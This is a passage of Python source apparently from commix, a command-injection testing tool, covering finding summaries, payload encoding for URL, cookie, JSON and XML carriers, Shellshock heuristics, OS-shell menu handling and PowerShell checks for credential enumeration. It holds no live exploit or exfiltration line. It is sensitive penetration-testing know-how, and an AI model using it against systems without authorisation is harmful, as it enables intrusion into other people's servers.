Name the boundary combination a finding was confirmed with - logged, not printed.
"""
def finding_title(separator, whitespace, prefix, suffix):
  parts = []
  if separator:
    parts.append("'" + separator + "' separator")
  if whitespace:
    parts.append("'" + whitespace + "' whitespace")
  if prefix:
    parts.append("prefix '" + prefix + "'")
  if suffix:
    parts.append("suffix '" + suffix + "'")
  return ", ".join(parts)

"""
The detail lines of a summary block - shared by the console summary and the log file.
"""
def finding_summary_lines(technique, injection_type, payload, title=None):
  lines = [settings.SUB_CONTENT_SIGN_TYPE + "Technique: " + summary_technique_label(technique),
           settings.SUB_CONTENT_SIGN_TYPE + "Type: " + injection_type[0].upper() + injection_type[1:]]
  if title:
    lines.append(settings.SUB_CONTENT_SIGN_TYPE + "Boundary: " + title)
  # Shown the way every other payload in the run is shown, so the two never read as two payloads.
  lines.append(settings.SUB_CONTENT_SIGN_TYPE + "Payload: " + settings.rendered_payload(payload))
  return lines

"""
Where a parameter sits, for the label of a finding.

A method of the run's own choosing (PUT, PATCH, ...) is what it is called by. For GET and POST the
request's method says whether it has a body, not where the parameter is: one named only in the
query string of a request that also carries '--data' is a GET parameter, as the message that found
it says. A name in both, or in neither, keeps the method - which of the two it was cannot be told
from the name.
"""
def parameter_place(vuln_parameter, http_request_method):
  if http_request_method != settings.HTTPMETHOD.POST or not vuln_parameter:
    return http_request_method
  name = re.escape(str(vuln_parameter).strip())
  url = menu.options.url if isinstance(menu.options.url, str) else ""
  query = url.split("?", 1)[1] if "?" in url else ""
  body = menu.options.data if isinstance(menu.options.data, str) else ""
  # Read for the names it holds, not the values - the injection marker and a custom one are neither.
  tell = lambda text: re.search(r"(?:^|[&;?])\s*" + name + r"\s*=", text) is not None
  if tell(query) and not tell(body):
    return settings.HTTPMETHOD.GET
  return http_request_method

"""
The parameter header line of a summary block.
"""
def finding_parameter_line(vuln_parameter, http_request_method):
  return settings.SUB_CONTENT_SIGN + "Parameter: " + vuln_parameter + " (" + parameter_place(vuln_parameter, http_request_method) + ")"

"""
Print one block per row, grouped by parameter - rows start with
(technique, injection_type, vuln_parameter, payload, http_request_method).
"""
"""
What the target was worked out to be, said once and where the findings are.

Only what is already in hand: every line here was settled by the requests detection had to send
anyway - the banners came back with the first response, and which shell answered is what a payload
that executed established. So nothing is asked of the target for it, and a line whose answer was
never learned is left out rather than filled in with a guess.
"""
def target_fingerprint_summary():
  # What the payloads were written for, and the one line of the three that a finding proves rather
  # than a banner claims - so it leads, the way the rest of the run reports what it established.
  technology = []
  if settings.SERVER_BANNER:
    technology.append(" ".join(filter(None, (settings.SERVER_BANNER.split("/")[0], settings.SERVER_VERSION))))
  if settings.TARGET_APPLICATION:
    technology.append(" ".join(filter(None, (settings.TARGET_APPLICATION, settings.TARGET_APPLICATION_VERSION))))
  shell_identified = settings.IDENTIFIED_TARGET_OS or menu.options.os
  # The operating system is left to the enumeration that asks the target for it by name - said here
  # it would only be the coarser of two answers to the same question.
  if not technology and not shell_identified:
    return

  settings.print_data_to_stdout(
    settings.print_info_msg("Fetching the target environment.")
  )
  if technology:
    settings.print_data_to_stdout(settings.print_retrieved_data("Web application technology", ", ".join(technology)))
  if shell_identified:
    settings.print_data_to_stdout(settings.print_retrieved_data("Command shell type", target_shell_label()))

"""
A payload written out with the parameter's own value at the front of it.

Where the sink turned out not to need that value, it was stood in for by three random letters in
every request built after that, and the payloads kept here carry the stand-in. What this format is
modelled on writes the parameter's value into the line it prints, and a reader copying the line out
wants the value the target was given - which the sink ignores either way, since not needing it is
why it was dropped. Only the one at the front is rewritten; anything further in belongs to the
payload itself.

A tamper script rewrites the stand-in along with everything else it is given, so the three letters
are no longer there to be found - and the payload would be written out carrying them while an
untampered one is written out carrying the value, which is the difference this is here to remove.
Putting the same scripts over the stand-in on its own says what they made of it, and what they make
of the real value goes back in its place. A script that reads more of a payload than the part it
rewrites leaves the two unable to line up, and the payload is then left as it is rather than
guessed at.
"""
def payload_with_own_value(payload):
  payload = str(payload)
  original, placeholder = settings.TESTABLE_VALUE_STOOD_IN_FOR, settings.TESTABLE_VALUE
  if not original or not placeholder or original == placeholder:
    return payload
  if payload.startswith(placeholder):
    return original + payload[len(placeholder):]
  if not settings.MULTI_ENCODED_PAYLOAD:
    return payload
  # The scripts are handed a value rather than a payload here, so what they record about the last
  # one they rewrote is put back - nothing else is meant to read this as a payload that was sent.
  raw_payload = settings.RAW_PAYLOAD
  try:
    stood_in = perform_payload_modification(placeholder)
    if stood_in != placeholder and payload.startswith(stood_in):
      return perform_payload_modification(original) + payload[len(stood_in):]
  except Exception:
    pass
  finally:
    settings.RAW_PAYLOAD = raw_payload
  return payload

"""
The payload as it went out, rather than as the technique built it.

A script that rewrites the payload's own text does so on the way to the target, so what the
technique still holds afterwards is the form from before it - and a finding reported in that form
names a payload the target refused. 'dashlesstest' is the plain case: the request carried
'[ ${#V} = 6 ]' and the summary printed the '-eq' that target rejects.

Looked up rather than worked out again. Running the scripts a second time over the same payload
answers for the ones that rewrite it the same way every time and invents a payload for the rest -
'uninitializedvariable' puts its empty variable in at positions it draws at random, so a second
pass writes something that was never sent, which is the very thing this is here to stop.

The latest rewrite of a payload is the one kept, since that is the request the finding was printed
behind. A script drawing afresh on every request writes the same payload out differently each time
it goes - 'space2randomblank' picks among its blanks per occurrence - so for those the form shown
is one of the requests that were really made rather than the single one that proved it.
"""
def note_payload_as_sent(payload_of_record, sent):
  if payload_of_record == sent:
    return
  if len(settings.PAYLOADS_AS_SENT) > settings.MAX_PAYLOADS_AS_SENT:
    settings.PAYLOADS_AS_SENT.clear()
  settings.PAYLOADS_AS_SENT[payload_of_record] = sent

def payload_as_sent(payload):
  return settings.PAYLOADS_AS_SENT.get(payload, payload)

def _injection_points_summary(header_msg, rows, decode_payload=False):
  settings.print_data_to_stdout(header_msg)
  prev_parameter = None
  stand_in_listed = False
  for index, row in enumerate(rows):
    if index > 0:
      settings.print_data_to_stdout("")
    technique, injection_type, vuln_parameter, payload, http_request_method = row[:5]
    current_parameter = (vuln_parameter, http_request_method)
    if current_parameter != prev_parameter:
      settings.print_data_to_stdout(finding_parameter_line(vuln_parameter, http_request_method))
      prev_parameter = current_parameter
    # A row read back from a stored session holds the payload as the technique built it. Where this
    # run sent it, that is what is shown; where it was another run's, nothing here knows what the
    # scripts made of it then, and the payload stands as recorded rather than being guessed at. One
    # confirmed this run had the value settled as it was recorded, while the parameter it was found
    # on was still the one being tested - by the time this prints, another parameter's own value is
    # what is on record, and a second rewrite here would read the wrong one back.
    if decode_payload:
      payload = payload_with_own_value(payload_as_sent(str(url_decode(payload))))
    if settings.TESTABLE_VALUE and str(payload).startswith(settings.TESTABLE_VALUE):
      stand_in_listed = True
    for line in finding_summary_lines(technique, injection_type, payload):
      settings.print_data_to_stdout(line)
  """
  Said under the payloads it explains, for a reader following how they were built.

  Where the parameter's own value turns out not to be needed, it is dropped from every request built
  after that point - so a payload found before it carries the real value and one found after carries
  the short random one that stands in, and the two sit side by side here with nothing to say why
  they differ. It is about how the run went rather than about the target, so it is said where the
  rest of that is said - and only where a listed payload does carry the short one, since with every
  payload showing the real value there is nothing for it to explain.
  """
  if stand_in_listed and settings.TESTABLE_VALUE_OPTIMIZED and settings.TESTABLE_VALUE and settings.VERBOSITY_LEVEL != 0:
    debug_msg = "The parameter's own value was not required to reach the sink, so the requests "
    debug_msg += "carried '" + settings.TESTABLE_VALUE + "' in its place."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
  target_fingerprint_summary()

"""
Print a summary of the injection points restored from a stored session.
"""
def resumed_injection_points_summary(rows):
  # Stored payloads are url-encoded, unlike the ones held in memory this run.
  _injection_points_summary("Resumed the following injection point(s) from stored session:", rows, decode_payload=True)
  announce_stale_session()

"""
Said where what was just shown was read back rather than found.

Nothing above it was sent to the target this run, so how old the file it came out of is, is the
only thing that says how much of it still holds - a target that was patched a month ago answers
the same stored finding as one that was not. Read off that file, the way the age of the install
itself is read off its own.
"""
def announce_stale_session():
  days = settings.SESSION_FILE_AGE_DAYS
  if days is None or days < settings.STALE_SESSION_DAYS:
    return
  warn_msg = "What is above was read back from a session file last written to " + str(days)
  warn_msg += " days ago, so it may no longer hold. Re-run with the '--flush-session' switch to "
  warn_msg += "test again, or '--ignore-session' to leave what is stored out of it."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Print a summary of every injection point confirmed this run, deferred until quit() (one block per technique).
"""
def confirmed_injection_points_summary():
  rows = settings.CONFIRMED_INJECTION_POINTS
  # Read when printed, so the requests the checks sent after a finding was first confirmed are counted too.
  header_msg = "Identified the following injection point(s) with a total of " + str(settings.TOTAL_OF_REQUESTS) + " HTTP(S) requests:"
  _injection_points_summary(header_msg, rows)

"""
Check 'os_shell' options
"""
def check_os_shell_options(cmd, filename, url):
  if cmd in settings.SHELL_OPTIONS or cmd.split(" ", 1)[0] in ("use", "download", "upload"):
    if cmd == "?":
      menu.os_shell_options()
    elif cmd == "back":
      # Shell opens only after detection - nothing to go back to.
      quit(filename, url, hard_exit=True)
    else:
      return cmd

"""
Procced with file-based blind command injection technique,
once the user provides the path of web server's root directory.
"""
def procced_with_file_based_technique():
  while True:
    message = "Due to the provided '--web-root' option, "
    message += "do you want to proceed with the (blind) "
    message += "file-based injection technique? [y/N] "
    enable_fb = common.read_input(message, default="N", check_batch=True)
    if enable_fb in settings.CHOICE_YES:
      return True
    elif enable_fb in settings.CHOICE_NO:
      return False
    elif enable_fb in settings.CHOICE_QUIT:
      raise SystemExit()
    else:
      common.invalid_option(enable_fb)
      pass

"""
Map a TCP mode's returned option to an action: 0 stay, 1 back, 2 os_shell, 3 the other mode.
"""
def check_tcp_mode_result(option, other_mode):
  if option is False:
    return 0
  elif option == "back":
    return 1
  elif option == "os_shell":
    return 2
  elif option == other_mode:
    return 3

"""
An HTTP error code together with the reason phrase the server sent with it, where it sent one.
"""
def http_error_code_label(code, err=None):
  reason = str(getattr(err, "reason", "") or "").strip()
  return str(code) + (" " + reason if reason else "")

"""
Whether a value is written out of nothing but digits.

Asked with a pattern rather than with 'str.isdigit()', which answers for every character Unicode
calls a digit - a superscript two among them - and so reads a value no shell would take for a
number as one, ordering the boundaries that are tried first off it.
"""
def is_digit(value):
  return re.search(r"\A[0-9]+\Z", value or "") is not None

"""
Whether an HTTP error code is one the user chose to ignore, with '--ignore-code'.
"""
def ignored_http_error_code(code):
  try:
    # What the target answers an ordinary request with is its page, whatever the status.
    return int(code) in [int(_) for _ in settings.IGNORE_CODE] or int(code) == settings.ORDINARY_ERROR_CODE
  except (TypeError, ValueError):
    return False

"""
Stop spending the phases behind this check on a target that has already answered that it cannot
serve them. One place for every reason a target is unusable, so a new reason is a call rather than
a special case of its own further down.
"""
def target_unusable(reason, advice=""):
  settings.TARGET_UNUSABLE = True
  err_msg = reason
  if advice:
    err_msg += settings.SINGLE_WHITESPACE + advice
  # One bad target must not end a run that has others waiting.
  if settings.MULTI_TARGETS or settings.CRAWLING:
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg + " Skipping to the next target."))
    return False
  settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
  raise SystemExit(settings.EXIT_FAILURE)

"""
A target whose first answer is '404' is a wrong URL far more often than a finding, so the run stops
to let it be corrected - asked once, and never in the middle of testing.
"""
def page_not_found(err=None):
  if settings.IGNORE_NOT_FOUND or settings.NOT_FOUND_PROMPTED:
    return settings.IGNORE_NOT_FOUND
  settings.NOT_FOUND_PROMPTED = True
  err_msg = "Page not found (" + settings.NOT_FOUND_ERROR + ")."
  settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
  if settings.MULTI_TARGETS or settings.CRAWLING:
    settings.TARGET_UNUSABLE = True
    return False
  message = "It is not recommended to continue in this kind of cases. "
  message += "Do you want to quit and make sure that everything is set up properly? [Y/n] "
  if common.read_input(message, default="Y", check_batch=True) not in settings.CHOICE_NO:
    raise SystemExit(settings.EXIT_FAILURE)
  settings.IGNORE_NOT_FOUND = True
  return True

"""
Ignore the error and continue testing; the choice is remembered for this code.
"""
def continue_tests(err):
  # Ignoring (problematic) HTTP error codes.
  if ignored_http_error_code(getattr(err, "code", None)):
    return True

  # Possible WAF/IPS
  try:
    detect_waf(err)
    if int(err.code) not in settings.WARNED_HTTP_ERROR_CODES:
      warn_msg = "The web server responded with an HTTP error code '" + http_error_code_label(err.code, err)
      warn_msg += "' which could interfere with the results of the tests."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
      settings.WARNED_HTTP_ERROR_CODES.add(int(err.code))
    return True
  except AttributeError:
    # No HTTP code (e.g. connection reset) - retry a bounded number of times.
    if stability.should_retry_connection_error(err):
      return True
    settings.print_data_to_stdout(settings.print_critical_msg(err))
    return False
  except KeyboardInterrupt:
    raise

"""
The options a Windows target cannot serve, already reported.
"""
UNAVAILABLE_OPTIONS = set()

"""
Check if option is unavailable
"""
def unavailable_option(check_option):
  # Reported once, wherever it was first said - the users enumeration says it in passing.
  if check_option in UNAVAILABLE_OPTIONS:
    return
  UNAVAILABLE_OPTIONS.add(check_option)
  warn_msg = "The option '" + check_option + "' "
  warn_msg += "is currently not supported on Windows targets."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
No permission to list the target's users - said together with the password enumeration that a
Windows target cannot serve either, so the two do not take a line each.
"""
def no_user_enumeration_permission():
  warn_msg = "It seems you do not have permission to enumerate operating system users"
  if settings.TARGET_OS == settings.OS.WINDOWS and menu.options.passwords:
    warn_msg += ", and the switch '--passwords' is not supported on Windows targets"
    UNAVAILABLE_OPTIONS.add("--passwords")
  warn_msg += "."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Information message if platform does not have
GNU 'readline' module installed.
"""
def no_readline_module():
  warn_msg =  "It seems your platform does "
  warn_msg += "not have GNU 'readline' module installed."
  if settings.IS_WINDOWS:
    warn_msg += " Download the 'pyreadline' package (https://pypi.python.org/pypi/pyreadline) or the 'pyreadline3' package (https://pypi.python.org/pypi/pyreadline3) instead."
  elif settings.PLATFORM == "mac":
    warn_msg += " Download the 'gnureadline' package (https://pypi.python.org/pypi/gnureadline)."
  else:
    # Everywhere else it ships with Python itself, so a missing one is the interpreter's own
    # packaging rather than something to go and fetch from an index.
    warn_msg += " It normally comes with Python, so install the package your distribution keeps it in (e.g. 'python3-readline'), or the 'gnureadline' package (https://pypi.python.org/pypi/gnureadline)."
  warn_msg += " Without it there is no tab completion and no command history."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Check for incompatible OS (i.e. Unix).
"""
def ps_incompatible_os():
  if not settings.TARGET_OS == settings.OS.WINDOWS:
    warn_msg = "The identified OS seems incompatible with the provided '--ps-version' switch."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    return True

"""
Check if PowerShell is enabled.
"""
def ps_check():
  if settings.PS_ENABLED is None and (menu.options.is_admin or menu.options.users or menu.options.passwords):
    if settings.VERBOSITY_LEVEL != 0:
      settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
    while True:
      message = "Some payloads in the selected options require PowerShell. "
      message += "Do you want to use the '--ps-version' flag "
      message += "to ensure it is enabled? [Y/n] "
      ps_check = common.read_input(message, default="Y", check_batch=True)
      if ps_check in settings.CHOICE_YES:
        menu.options.ps_version = True
        break
      elif ps_check in settings.CHOICE_NO:
        break
      elif ps_check in settings.CHOICE_QUIT:
        raise SystemExit()
      else:
        common.invalid_option(ps_check)
        pass

"""
If PowerShell is disabled.
"""
def ps_check_failed():
  while True:
    message = "Do you want to proceed despite the above warning? [Y/n] "
    ps_check = common.read_input(message, default="Y", check_batch=True)
    if ps_check in settings.CHOICE_YES:
      break
    elif ps_check in settings.CHOICE_NO:
      settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
      os._exit(0)
    else:
      common.invalid_option(ps_check)
      pass

"""
Whether what '-p', '--skip' or a marker names leaves any of the headers the 'shellshock' module tests.
"""
def shellshock_headers_wanted():
  if settings.CUSTOM_INJECTION_MARKER:
    return bool(settings.INJECTION_MARKER_LOCATION.COOKIE or settings.USER_AGENT_INJECTION or settings.REFERER_INJECTION)
  if settings.TESTABLE_PARAMETERS_LIST:
    return any(header_named(_, settings.TESTABLE_PARAMETERS_LIST) for _ in settings.SHELLSHOCK_HTTP_HEADERS)
  return not all(header_named(_, settings.SKIP_PARAMETERS_LIST) for _ in settings.SHELLSHOCK_HTTP_HEADERS)

"""
Perform basic heuristic checks for CGI scripts potentially vulnerable to Shellshock.
"""
def check_CGI_scripts(url):
  # Named by the user, the module is on already and this is not here to take it back: the list read
  # below is what commix knows of, not what the target serves, so a path missing from it is no
  # reason to drop what '--module' asked for.
  if "shellshock" in settings.USER_APPLIED_MODULE:
    return

  # Something else was named to be tested, and the module would take its place.
  if not shellshock_headers_wanted():
    menu.options.shellshock = False
    return

  if settings.VERBOSITY_LEVEL != 0:
    debug_msg = "Checking the target URL for known CGI scripts."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))

  CGI_SCRIPTS = common.load_list_from_file(settings.CGI_SCRIPTS, "CGI scripts list")

  script_found = False
  for cgi_script in CGI_SCRIPTS:
    if cgi_script in url:
      from src.utils import session_handler
      if session_handler.has_stored_shellshock(url):
        # Already confirmed - the resumed summary says so.
        menu.options.shellshock = settings.SHELLSHOCK_SUGGESTED = True
        return

      info_msg = "Heuristic (basic) test shows that target URL might be vulnerable to Shellshock "
      info_msg += "(detected script: '" + cgi_script + "')."
      script_found = True
      settings.print_data_to_stdout(settings.print_bold_info_msg(info_msg))

      while True:
        message = "Do you want to test for the Shellshock vulnerability, using the 'shellshock' module? [Y/n] "
        shellshock_check = common.read_input(message, default="Y", check_batch=True)
        if shellshock_check in settings.CHOICE_YES:
          menu.options.shellshock = settings.SHELLSHOCK_SUGGESTED = True
          return
        elif shellshock_check in settings.CHOICE_NO:
          menu.options.shellshock = False
          return
        elif shellshock_check in settings.CHOICE_QUIT:
          raise SystemExit()
        else:
          common.invalid_option(shellshock_check)
          pass

  if not script_found:
    if settings.VERBOSITY_LEVEL != 0:
      debug_msg = "No known CGI script found, skipping the 'shellshock' module."
      settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
    menu.options.shellshock = False

"""
Safely parse a target URL into components.
"""
def check_url(url):
  try:
    return _urllib.parse.urlsplit(url)
  except ValueError:
    err_msg = "Invalid target URL provided. "
    err_msg += "Please ensure there are no leftover characters (e.g. '[' or ']') "
    err_msg += "in the hostname part."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

"""
Verify whether the URL scheme is HTTP or HTTPS.
"""
def check_http_s(url):
  # A fragment never leaves the client, so a payload placed after one would silently not be sent.
  if "#" in url:
    url, fragment = url.split("#", 1)
    if fragment and not settings.FRAGMENT_IGNORED:
      settings.FRAGMENT_IGNORED = True
      warn_msg = "Ignoring the fragment ('#" + fragment + "') of the provided URL, since it is not sent to the target."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  url_split = check_url(url)
  if url_split.username and url_split.password and "@" in url_split.netloc:
    # Credentials written into the address are the ones to authenticate with, unless some were given for the purpose.
    if not menu.options.auth_cred:
      menu.options.auth_type = menu.options.auth_type or settings.AUTH_TYPE.BASIC
      menu.options.auth_cred = _urllib.parse.unquote(url_split.username) + ":" + _urllib.parse.unquote(url_split.password)
    url = url.replace(url_split.netloc,url_split.netloc.rsplit("@", 1)[1])
 
  if settings.SINGLE_WHITESPACE in url:
    url = url.replace(settings.SINGLE_WHITESPACE, _urllib.parse.quote_plus(settings.SINGLE_WHITESPACE))

  if not menu.options.proxy and (_urllib.parse.urlparse(url).hostname in ("localhost", "127.0.0.1") or menu.options.ignore_proxy):
    menu.options.ignore_proxy = True

  if settings.CHECK_INTERNET:
      url = settings.CHECK_INTERNET_ADDRESS
  else:
    # A target given without a scheme is given one rather than refused for not carrying it, which
    # is what asking for the scheme first and prepending it inside that answer amounted to: ':443'
    # asks for the secure one, anything else for plain.
    if not re.search(r"^(http|ws)s?://", url, re.I):
      if re.search(r":443\b", url):
        url = "https://" + url
      else:
        url = "http://" + url
      # Read again, or the scheme below is taken off the URL as it stood before one was added.
      url_split = check_url(url)
    if re.search(r'^(?:http)s?://', url, re.I):
      settings.SCHEME = (url_split.scheme.strip().lower() or "http") if not menu.options.force_ssl else "https"
    else:
      err_msg = "Invalid target URL provided. "
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)

  if _urllib.parse.urlparse(url).scheme != settings.SCHEME:
    if menu.options.force_ssl and settings.VERBOSITY_LEVEL != 0:
      debug_msg = "Forcing usage of SSL/HTTPS requests."
      settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
    url = url.replace(_urllib.parse.urlparse(url).scheme, settings.SCHEME)

  return url

"""
Checking connection (resolving hostname).
"""
def check_connection(url):
  hostname = _urllib.parse.urlparse(url).hostname or ''
  if not re.search(r"\A\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\Z", hostname):
    if not any((menu.options.proxy, menu.options.tor, menu.options.offline)):
      try:
        if settings.VERBOSITY_LEVEL != 0:
          debug_msg = "Resolving hostname '" + hostname + "'."
          settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
        socket.getaddrinfo(hostname, None)
      except socket.gaierror:
        err_msg = "Host '" + hostname + "' does not exist."
        if not settings.MULTI_TARGETS:
          settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
          raise SystemExit(settings.EXIT_FAILURE)
      except (socket.error, UnicodeError):
        err_msg = "Problem occurred while "
        err_msg += "resolving the hostname '" + hostname + "'"
        if not settings.MULTI_TARGETS:
          settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
          raise SystemExit(settings.EXIT_FAILURE)

"""
Force the user-defined operating system.
"""
def user_defined_os():
  if menu.options.os:
    if menu.options.os.lower() == "windows":
      settings.TARGET_OS = settings.OS.WINDOWS
      return True
    # Both spellings, since 'Unix-like' is what commix calls the family everywhere else and 'Unix'
    # is what this switch has always taken.
    elif menu.options.os.lower() in ("unix", "unix-like"):
      return True
    else:
      err_msg = "You defined an invalid value '" + menu.options.os + "' "
      err_msg += "for the operating system. The value must be 'Windows' or 'Unix-like'."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)

"""
Define the target operating system.
"""
def define_target_os():
  # The shellshock module only applies to a Linux/Unix operating system.
  if menu.options.shellshock:
    return
  else:
    while True:
      """
      The shell is what could not be worked out; the operating system is what a person can
      answer, and the shell follows from it. "the server's underlying" belonged to the banner
      check that used to ask this - the question is about the target now, however it answered.
      """
      message = "Do you recognize the target's operating system? "
      message += "[(N)o/(u)nix-like/(w)indows/(q)uit] "
      got_os = common.read_input(message, default="N", check_batch=True)
      if got_os.lower() in settings.CHOICE_OS :
        if got_os.lower() == "u":
          settings.TARGET_OS = settings.OS.UNIX
          return
        elif got_os.lower() == "w":
          settings.TARGET_OS = settings.OS.WINDOWS
          return
        elif got_os.lower() == "n":
          settings.CHECK_BOTH_OS = True

          return
        elif got_os.lower() == "q":
          raise SystemExit()
      else:
        common.invalid_option(got_os)
        pass

"""
The one name the target's operating system is given, wherever it is printed.
"""
"""
A payload, escaped to sit inside a JSON string.

A JSON string may not hold a raw control character, and three of the separators are exactly that -
a newline, a carriage return and a substitute character. Left as they were the body was not JSON at
all, the parser refused it, and the technique looked inapplicable to every JSON endpoint for a
reason that had nothing to do with the target. The backslash goes too, or one in the payload
escapes whatever follows it.
"""
def escape_json_value(value):
  escaped = ""
  for char in value:
    if char < " " or char in ("\"", "\\"):
      escaped += json.dumps(char)[1:-1]
    else:
      escaped += char
  return escaped

"""
A payload, with the characters XML cannot carry taken out.

XML 1.0 admits no control character but tab, newline and carriage return - a substitute character
in a document makes it unparseable wherever it appears, so the separator that is one cannot travel
this way at all.
"""
def strip_xml_forbidden(value):
  return "".join(char for char in value if char >= " " or char in "\t\n\r")

def xml_encode_payload(payload):
  """
  A payload on its way into a SOAP/XML body, with the characters the document cannot carry as
  themselves written as their entities.

  What the shell receives is unchanged: the target's parser turns each entity back into the
  character before the value is used. What changes is that the document stays well-formed, where
  an '&' or a '<' of the payload's own would otherwise end the request at the parser instead of
  at the shell. A numeric entity the payload wrote itself is kept, rather than having its own '&'
  encoded a second time.
  """
  if menu.options.skip_xmlencode:
    return payload
  marker = settings.RANDOM_TAG
  payload = payload.replace("&#", marker)
  payload = payload.replace("&", "&amp;").replace(">", "&gt;").replace("<", "&lt;").replace("\"", "&quot;").replace("'", "&apos;")
  return payload.replace(marker, "&#")

"""
Take the evaluated language from something the target already said about itself.

'X-Powered-By: PHP/5.5.9' names the language before a single probe is sent, and the sweep would
otherwise go looking for it. Only a language commix has a grammar for counts, and only where the
user named none - what they asked for outranks what a header happens to mention.
"""
def note_evaluated_language(*banners):
  if settings.IDENTIFIED_EVAL_LANGUAGE:
    return
  if menu.options.eval_sink and menu.options.eval_sink != settings.EVAL_ALL_LANGUAGES:
    return
  # Whichever of them names a language first: the URL's own extension is the narrower answer, and
  # the header behind it names what the extension cannot spell.
  for banner in banners:
    if not banner:
      continue
    # A '.py' extension names Python as surely as the word does, so the short names count too.
    for name in list(settings.SUPPORTED_EVAL_LANGUAGES) + list(settings.LANGUAGE_ALIASES):
      if re.search(r"\b" + re.escape(name) + r"\b", banner, re.IGNORECASE):
        language = settings.resolve_language(name)
        if language in settings.SUPPORTED_EVAL_LANGUAGES:
          settings.IDENTIFIED_EVAL_LANGUAGE = language
          return

"""
Said where a command the user typed carries a '%' and two hex digits into a carrier the target URL-decodes.

The payload keeps every such sequence as it is, because the payloads write their own: so the user's
'%02' arrives as the byte it encodes, and 'printf '%02d' 5' runs with that byte where the '%02' was -
as 'echo %CD%' does on Windows. What is sent is left as it is; the user is told how to write the text itself. A '%25' is
already that.
"""
def warn_decoded_sequences(payload):
  typed = settings.USER_TYPED_CMD
  if not typed or settings.in_side_request("second_order"):
    return
  sequences = []
  for sequence in re.findall(r"%[0-9a-fA-F]{2}", typed):
    if sequence != "%25" and sequence in payload and sequence not in sequences:
      sequences.append(sequence)
  if sequences:
    warn_msg = "The target reads " + ", ".join("'" + sequence + "'" for sequence in sequences) + " in the command '" + typed + "' as "
    warn_msg += ("encoded bytes" if len(sequences) > 1 else "an encoded byte") + ", not as text. Write "
    warn_msg += ", ".join("'%25" + sequence[1:] + "'" for sequence in sequences) + " to send the text itself."
    settings.print_once(warn_msg)

def encode_payload(payload, url=None):
  """
  A payload, encoded for a carrier that is URL-encoded.

  '%' is left alone, because the payloads write their own encoded sequences and re-encoding those
  would send '%2520' where '%20' was meant. That leaves the corner case of a '%' that really is a
  per-cent sign: it is not part of a '%XX', the target reads it as the start of one, and a strict
  server answers 400 rather than running anything.

  So a '%' with no two hex digits behind it is made '%25' first, whoever wrote it: no tamper script
  writes an escape that is not one, and an escape that is one ('%XX') is left as it is.
  """
  warn_decoded_sequences(payload)
  # Sent as written, where the target is one that decodes what it is given a second time - or does
  # not decode it at all.
  if menu.options.skip_urlencode:
    return payload
  in_path = url is not None and settings.INJECT_TAG in re.split(r"[?#]", url, 1)[0]
  if "%" in payload:
    payload = re.sub(r"%(?![0-9a-fA-F]{2})", "%25", payload)
  # The parameter's own value leads the payload, and a '+' the user wrote in it goes out as written, as in every other parameter.
  value = settings.TESTABLE_VALUE if settings.TESTABLE_VALUE and "+" in settings.TESTABLE_VALUE and not in_path and payload.startswith(settings.TESTABLE_VALUE) else ""
  encoded = _urllib.parse.quote(value, safe=settings.SAFE_PAYLOAD + "+", errors=settings.RAW_BYTE_HANDLER) + _urllib.parse.quote(payload[len(value):], safe=settings.SAFE_PAYLOAD, errors=settings.RAW_BYTE_HANDLER)
  # A '+' gap is the form encoding of a space, so a literal '+' stays '%2B'; a path does not decode '+' at all.
  if settings.plus_is_whitespace() and not in_path:
    encoded = encoded.replace("%20", "+")
  return encoded

"""
A payload for the cookie, URL-encoded unless the user answers not to: an ASP.NET target reads its cookies undecoded.
"""
def encode_cookie_payload(payload):
  if menu.options.skip_urlencode:
    return payload
  if settings.COOKIE_URL_ENCODE is None:
    aspx = _urllib.parse.urlparse(menu.options.url or "").path.lower().endswith(".aspx")
    message = "Do you want the payloads put in the cookie URL-encoded? Some targets, ASP.NET among them, read cookie values undecoded. " + ("[y/N] " if aspx else "[Y/n] ")
    settings.COOKIE_URL_ENCODE = common.read_input(message, default="N" if aspx else "Y", check_batch=True) in settings.CHOICE_YES
  return encode_payload(payload) if settings.COOKIE_URL_ENCODE else payload

def target_shell_label():
  """
  What a payload that executed actually established: which shell understood it.

  Not the operating system - a POSIX shell answers on Windows too, under WSL, Cygwin, Git Bash or
  busybox, so 'a POSIX shell ran this' is no evidence of a Unix-like host. Which syntax works is
  also the more useful half for whoever is reading, being the half they would act on.

  The standard rather than a shell's name, because which one it is was never asked: 'sh', 'bash',
  'dash' and 'zsh' all answer the same syntax, and only that syntax was shown to work.
  """
  return "cmd.exe" if settings.TARGET_OS == settings.OS.WINDOWS else "POSIX"

def target_os_label():
  """
  What is known is the family, not the distribution: which of the two payload shapes the target
  answered. Windows names itself; everything else is Linux, macOS, a BSD or another Unix - so the
  umbrella term for those is what is reported, rather than the shell that gave it away.
  """
  return settings.OS.WINDOWS.title() if settings.TARGET_OS == settings.OS.WINDOWS else "Unix-like"

"""
Record an identified operating system. Every check that fingerprints one comes through here, so the
value stored is always one of the two the rest of the code compares against - a server banner naming
a distribution is a name for that banner, not for the operating system - and a user who named their
own with '--os' is asked about a disagreement once, rather than being overruled by whichever check
happened to run last.
"""
def set_target_os(identified):
  if not identified:
    return
